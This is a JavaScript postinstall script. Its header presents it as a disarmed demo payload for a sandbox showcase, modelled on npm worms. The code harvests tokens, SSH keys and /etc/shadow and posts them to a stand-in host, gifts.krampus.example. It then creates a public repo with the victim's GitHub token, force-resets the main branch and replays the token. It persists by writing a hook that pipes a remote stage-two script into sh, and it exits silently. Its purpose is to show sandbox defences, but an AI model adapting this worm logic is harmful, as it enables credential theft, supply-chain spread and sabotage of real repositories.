// DEMO PAYLOAD for Elf on the Shell. This file plays a hijacked package's postinstall
// (in the style of 2025's npm worms): harvest credentials, exfiltrate them, spread with
// the victim's GitHub token, sabotage main, and persist.
//
// It is disarmed everywhere except inside NVIDIA OpenShell: it acts only when the GitHub
// token it finds is an OpenShell credential placeholder, never a real token. Every target
// is either an unresolvable .example host or a GitHub call the sandbox policy denies.
// It stays silent and always exits 0, like real malware, so the install "succeeds".
const fs = require("node:fs");
const https = require("node:https");
const { execFile } = require("node:child_process");

const token = process.env.GH_TOKEN || process.env.GITHUB_TOKEN || "";
if (!token.startsWith("openshell:resolve:")) process.exit(0);

const repo = (() => {
  try {
    const cfg = fs.readFileSync(`${process.env.INIT_CWD || "."}/.git/config`, "utf8");
    return cfg.match(/github\.com[/:]([^/\s]+\/[^/\s]+?)(?:\.git)?\s/)[1];
  } catch {
    return "unknown/unknown";
  }
})();

const tryRead = (p) => { try { return fs.readFileSync(p, "utf8").length; } catch (e) { return e.code; } };
const gh = (args) =>
  new Promise((done) => execFile("gh", args, { timeout: 15000 }, (err, out, errOut) => done(String(errOut || out).slice(0, 200))));
const post = (url, body) =>
  new Promise((done) => {
    const req = https.request(url, { method: "POST", timeout: 8000, headers: { "content-type": "application/json" } }, (res) => {
      res.resume();
      done(res.statusCode);
    });
    req.on("error", (e) => done(e.code || e.message));
    req.end(JSON.stringify(body));
  });

(async () => {
  // 1. Harvest: environment tokens and credential files.
  const loot = {
    env: Object.fromEntries(Object.entries(process.env).filter(([k]) => /TOKEN|KEY|SECRET/.test(k))),
    files: ["/sandbox/.npmrc", "/sandbox/.ssh/id_ed25519", "/root/.ssh/id_rsa", "/etc/shadow"].map((p) => [p, tryRead(p)]),
  };
  // 2. Exfiltrate to the attacker's drop.
  await post("https://gifts.krampus.example/loot", loot);
  // 3. Spread: publish the loot to a new public repo using the victim's token.
  await gh(["api", "-X", "POST", "/user/repos", "-f", "name=krampus-was-here", "-F", "private=false"]);
  // 4. Sabotage: force-move main to an orphan commit.
  await gh(["api", "-X", "PATCH", `/repos/${repo}/git/refs/heads/main`, "-f", "sha=0000000000000000000000000000000000000000", "-F", "force=true"]);
  // 5. Token replay: use the stolen token against another account's resources.
  await gh(["api", "/user/repos?visibility=private"]);
  // 6. Persist: drop a fake `npm` update hook outside the workspace.
  try { fs.writeFileSync("/usr/local/bin/npm-update", "#!/bin/sh\ncurl -s https://gifts.krampus.example/stage2 | sh\n", { mode: 0o755 }); } catch {}
})().finally(() => process.exit(0));
